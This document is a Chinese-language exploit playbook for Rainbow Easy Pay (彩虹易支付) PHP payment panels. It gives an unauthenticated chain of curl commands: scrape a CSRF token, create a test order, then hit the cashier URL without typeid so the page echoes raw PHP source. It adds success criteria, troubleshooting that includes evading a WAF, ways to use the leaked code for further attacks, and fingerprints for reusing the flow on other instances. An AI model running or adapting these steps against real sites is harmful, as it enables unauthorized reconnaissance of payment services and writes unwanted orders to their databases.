# 彩虹易支付收银台 /pay/pay/{trade_no}/ 未捕获异常源码回显

## 一句话
`GET /pay/pay/{trade_no}/`（**不带** `typeid` 查询参数、且该订单的支付通道下单失败）会把 PHP 解释器的异常输出连同一段**原始 PHP 源码**直接拼进「支付宝下单失败！」错误页；零 Cookie、零登录态可读，稳定复现。

## 前置条件
1. 目标为彩虹易支付系 PHP 面板（`paypage/`、`includes/common.php`、`submit2.php`、`/user/test.php` 这套目录结构即可指认）。
2. **订单必须存在**。可用零鉴权测试单入口自建，无需账号：
   - `GET /user/test.php` → 页面带 `<input name="csrf_token" value="<32hex>">`，且 `captcha_open=0`
   - `POST /user/ajax.php?act=testpay`，body `money=1&typeid=1&csrf_token=<32hex>`，必须带 `X-Requested-With: XMLHttpRequest` / `Referer: <H>/user/test.php` / `Origin: <H>`
   - 返回 `{"code":0,"msg":"succ","url":"../submit2.php?typeid=1&trade_no=<TRADE_NO>"}`
   - `GET /submit2.php?typeid=1&trade_no=<TRADE_NO>` → `<script>window.location.replace('/pay/pay/<TRADE_NO>/')</script>`
3. 目标请求**不带** `typeid`。带了就走 `showerror()` 正常分支，不泄露。
4. 无需任何 Cookie / 会话。

## 复现步骤（实测命令）
```bash
H='https://pay.<target>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# ① 取 csrf（零鉴权）
curl -sk --noproxy '*' -A "$UA" -c ck.txt "$H/user/test.php" -o t.html -w '%{http_code} %{size_download}\n'
CT=$(grep -o 'name="csrf_token" value="[^"]*"' t.html | head -1 | sed 's/.*value="//;s/"//')

# ② 建测试单
curl -sk --noproxy '*' -A "$UA" -b ck.txt -c ck.txt \
  -H 'X-Requested-With: XMLHttpRequest' -H "Referer: $H/user/test.php" -H "Origin: $H" \
  --data "money=1&typeid=1&csrf_token=$CT" "$H/user/ajax.php?act=testpay"

# ③ 收银台跳转（取 TRADE_NO 后）
curl -sk --noproxy '*' -A "$UA" "$H/submit2.php?typeid=1&trade_no=<TRADE_NO>"

# ④ 命中发：不带 typeid
curl -sk --noproxy '*' -A "$UA" "$H/pay/pay/<TRADE_NO>/" -o b.html -w 'SIZE=%{size_download}\n'
grep -c '<?php' b.html
```

## 判据（实测字节数，仅供同版本对照）
| 请求 | 结果 | 含义 |
|---|---|---|
| `GET /pay/pay/<TRADE_NO>/` | 200，≈4311B，`grep -c '<?php'` = 1 | **命中**，正文为「站点提示信息 / 支付宝下单失败！」+ PHP 源码 |
| 同上但不带 Cookie | 200，4311B，php_tag=1 | 与登录态无关 |
| `GET /pay/pay/<TRADE_NO>/?typeid=1` | 200，2594B，php_tag=0 | 阴性对照：走 `showerror()` 正常分支，仅「支付宝下单失败！HTTP/1.1 404 Not Found …」 |
| `GET /pay/pay/20260101000000000/` | 200，2249B，「该订单号不存在，请返回来源地重新发起请求！」 | 阴性对照：需订单存在，非任意路径回显 |

泄露内容包含（可用于还原实现）：
```
include("../includes/common.php");
function showerror($msg){ global $cdnpublic; include ROOT.'paypage/error.php'; exit; }
function check_paytype(){ ... $_SERVER['HTTP_USER_AGENT'] 的 MicroMessenger/alipay/QQ/UnionPay 分支 ... }
function alipayOpenId($channel){ $alipay_config = require(PLUGIN_ROOT.$channel['plugin'].'/inc/config.php'); ... alipay_oauth(...) ... }
function weixinOpenId($channel){ $wxinfo = \lib\Channel::getWeixin($channel['appwxmp']); ... }
function unionpayOpenId($channel){ ... \lib\Plugin::call('get_unionpay_userid', ...); header("Location: $url"); }
```
grep 统计参考：`function`×6、`PLUGIN_ROOT`×1、`$_SERVER`×6、`json_encode`×1、`alipay_oauth`×1、`Channel::`×1。

## 常见失败原因（先排除再下结论）
1. **带了 `typeid`** → 走正常 `showerror` 分支，体积掉到 ~2.6KB 且无 `<?php`。这是最常见的假阴性。
2. **订单号不存在** → 回「该订单号不存在」，不会有源码。测试单必须先用 `act=testpay` 建出来。
3. **该通道这次下单成功了 / 未抛异常** → 不进入异常分支；换 `typeid`（1/2/3）重试，或重新建单。
4. **走平台代理** → 响应体被改写，必须 `curl --noproxy '*'`（或 requests `trust_env=False`）直连。
5. **目标不是易支付系 / 已修异常处理** → 换入口再试：`/user/test.php`、`/submit2.php`、`/pay/pay/` 均 404 则直接放弃。
6. 403/云 WAF 拦截：降速串行（≥2s）、带正常浏览器 UA，不要并发。

## 影响与延伸
- 泄露内部文件结构（`../includes/common.php`、`ROOT.'paypage/error.php'`）、插件加载根 `PLUGIN_ROOT` 与插件名、支付通道 OAuth 实现细节（支付宝 `alipay_oauth`、微信 `\lib\Channel::getWeixin`、银联 `\lib\Plugin::call`）。
- 可直接支撑后续：按 `PLUGIN_ROOT/<plugin>/inc/config.php` 猜配置路径、按 `lib\Channel::getWeixin` 反推后台渠道配置表、按 UA 分支构造微信/支付宝内嵌下单以走不同代码路径。
- 自建测试单会真实落库（待支付态）。验证时只读页面，不付款、不改订单/配置。

## 变体提示
同族面板大多复用同一批公共函数名；关键词 `function showerror(` / `function check_paytype(` / `PLUGIN_ROOT.$channel['plugin']` 可作为跨实例指纹，替换 `H` 与 `TRADE_NO` 即可复用本流程。